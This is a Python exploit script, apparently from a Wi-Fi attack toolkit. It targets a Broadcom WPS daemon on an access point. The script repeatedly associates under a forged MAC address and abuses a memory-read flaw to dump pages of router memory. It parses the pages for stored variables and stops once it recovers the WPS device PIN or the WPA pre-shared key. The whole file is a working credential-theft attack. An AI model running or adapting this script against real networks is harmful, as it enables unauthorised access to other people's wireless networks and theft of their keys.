#!/usr/bin/env python3
"""Walk the mc_dev WPS context with recovery-aware pacing.

Each attempt reads mc_dev from the struct tail, then one page at the next
rotating offset. A read leaves the reassembly dirty and the session spent, so
every attempt pays a recovery delay and opens a new session. Every complete
page is parsed for toad variable entries ([prev][next][size][name\\0][value])
and logged; only nonempty wps_device_pin or wl20_wpa_psk values stop the
grind.

usage:
  uv run python probe_grind.py <bssid> --minutes 25
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import random
import re
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_captures import LOGS_DIR, sink  # noqa: E402
from probe_dump import FRAG_MAX, Reader, TAIL_ADDR, MC_DEV_OFF  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

HERE = Path(__file__).resolve().parent
LOG = LOGS_DIR / "grind.log"
OFFSETS = [0x0, 0x300, 0x400, 0x200, 0x600]
TARGET_NAMES = {b"wps_device_pin", b"wl20_wpa_psk"}


def log(msg: str) -> None:
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    print(line, flush=True)
    with open(LOG, "a", encoding="utf-8") as f:
        f.write(line + "\n")


def fresh_mac(bssid: bytes) -> str:
    while True:
        b = bytes([0x02] + [random.randrange(256) for _ in range(5)])
        if b != bssid:
            return ":".join("%02x" % x for x in b)


def parse_entries(d: bytes):
    """Yield (name, value) for the [prev][next][size][name\\0][value] list."""
    out = []
    for o in range(0, len(d) - 16, 4):
        p1 = int.from_bytes(d[o:o + 4], "big")
        p2 = int.from_bytes(d[o + 4:o + 8], "big")
        size = int.from_bytes(d[o + 8:o + 12], "big")
        if not (0x10 <= size <= 0x600):
            continue
        if not all(p == 0 or 0x80000000 <= p < 0xA0000000 for p in (p1, p2)):
            continue
        ns = o + 12
        nul = d.find(b"\x00", ns, ns + 40)
        if nul <= ns:
            continue
        name = d[ns:nul]
        if len(name) < 3 or not all(0x20 <= c < 0x7F for c in name):
            continue
        end = min(o + size, len(d))
        val = d[nul + 1:end]
        out.append((o, name, val))
    return out


def analyze(data: bytes, target: int) -> bool:
    """Log strings and parsed entries; True if a key-looking entry appeared."""
    strings = [m.group() for m in re.finditer(rb"[ -~]{3,}", data)]
    hit = False
    log(f"page 0x{target:x}: {len(data)}B, {len(strings)} strings")
    for m in re.finditer(rb"[ -~]{4,}", data):
        log(f"    +0x{m.start():04x} {m.group()[:72]!r}")
    for o, name, val in parse_entries(data):
        shown = val[:48]
        log(f"    entry +0x{o:04x} {name.decode(errors='replace')!r} = {shown!r}")
        if name.lower() in TARGET_NAMES and val:
            log(f"*** TARGET ENTRY: {name.decode(errors='replace')} = {val!r}")
            hit = True
    return hit


async def run(cfg) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        log("no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            log("adapter connect failed")
            return 1
    except Exception as exc:
        log(f"adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=cfg.bssid.lower(), ssid=cfg.ssid, channel=cfg.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    deadline = time.monotonic() + cfg.minutes * 60
    pages = 0
    attempts = 0
    oi = 0
    fixed_mac = cfg.mac or fresh_mac(bssid)
    log(f"grind start: {cfg.minutes} min, page {cfg.length}B, mac {fixed_mac}")

    while time.monotonic() < deadline:
        attempts += 1
        fake = await iface.set_fake_mac(fixed_mac, bssid)
        if fake is None:
            log(f"attempt {attempts}: adapter cannot active-monitor")
            if time.monotonic() < deadline:
                await asyncio.sleep(5)
            continue
        our = str_to_mac(fake)
        transport = WlanTransport(iface, bssid, our)
        assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our,
                            assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                            auth_timeout=0.6, assoc_timeout=0.8)
        assoc.start()
        transport.start()
        delay = 25.0
        pause = True

        async def send(payload: bytes, _t=transport, _o=our) -> None:
            await _t.send_no_wait(M.build_data_frame(bssid, _o, bssid, payload))

        try:
            if not await assoc.associate(attempts=2):
                log(f"attempt {attempts}: assoc failed ({assoc.fail_reason})")
                delay = 75
                continue
            ident, wsc, early = await enter_wps(transport, send)
            if wsc is None or early is not None:
                log(f"attempt {attempts}: no window (id={ident} start={wsc} early={early})")
                delay = 90
                continue
            reader = Reader(transport, send, cfg.wait, log, session_id=wsc, debug=False)

            async def resession(_r=reader, _a=assoc) -> bool:
                """Re-associate and reseed the reader's WPS session."""
                if not await _a.associate(attempts=2):
                    return False
                _ident, _wsc, _early = await enter_wps(transport, send)
                if _wsc is None or _early is not None:
                    return False
                _r.session_started(_wsc)
                return True

            if not await reader.ensure_clean(resession):
                log(f"attempt {attempts}: could not reach a clean session")
                delay = 120
                continue
            tail = await reader.read(TAIL_ADDR, 64)
            if not tail or len(tail) < MC_DEV_OFF + 4:
                log(f"attempt {attempts}: tail read failed")
                delay = 120
                continue
            # The tail read left the daemon's reassembly state dirty; only a
            # completed reset clears it, and that reset may end the session.
            if not await reader.ensure_clean(resession):
                log(f"attempt {attempts}: could not reach a clean session after the tail read")
                delay = 120
                continue
            mc = int.from_bytes(tail[MC_DEV_OFF:MC_DEV_OFF + 4], "big")
            off = OFFSETS[oi % len(OFFSETS)]
            oi += 1
            target = mc + off
            data = await reader.read(target, cfg.length)
            if data and len(data) == cfg.length:
                pages += 1
                path = sink(f"grind_page_{target:08x}_{int(time.time())}.bin")
                path.write_bytes(data)
                if analyze(data, target):
                    log("*** target entry found; stopping")
                    pause = False
                    return 0
                delay = 180          # full settle: spent session + WPS context init
            else:
                size = len(data) if data else 0
                log(f"attempt {attempts}: page read failed at 0x{target:x} ({size}/{cfg.length}B)")
                delay = 120
        except Exception as exc:
            log(f"attempt error: {exc}")
            delay = 60
        finally:
            try:
                await iface.send_no_wait(build_client_leaving(bssid, our))
            finally:
                transport.stop()
                assoc.stop()
            if pause and time.monotonic() < deadline:
                await asyncio.sleep(delay)

    log(f"grind end: {attempts} attempts, {pages} pages")
    try:
        await iface.set_channel(ap.channel)
        await iface.close()
    except Exception:
        pass
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--minutes", type=float, default=25)
    parser.add_argument("--length", type=int, default=1024)
    parser.add_argument("--mac", default="", help="fixed forged STA MAC reused every attempt")
    parser.add_argument("--wait", type=float, default=4.0)
    args = parser.parse_args()
    if not 1 <= args.length < FRAG_MAX:
        parser.error("--length must be between 1 and 1397")
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
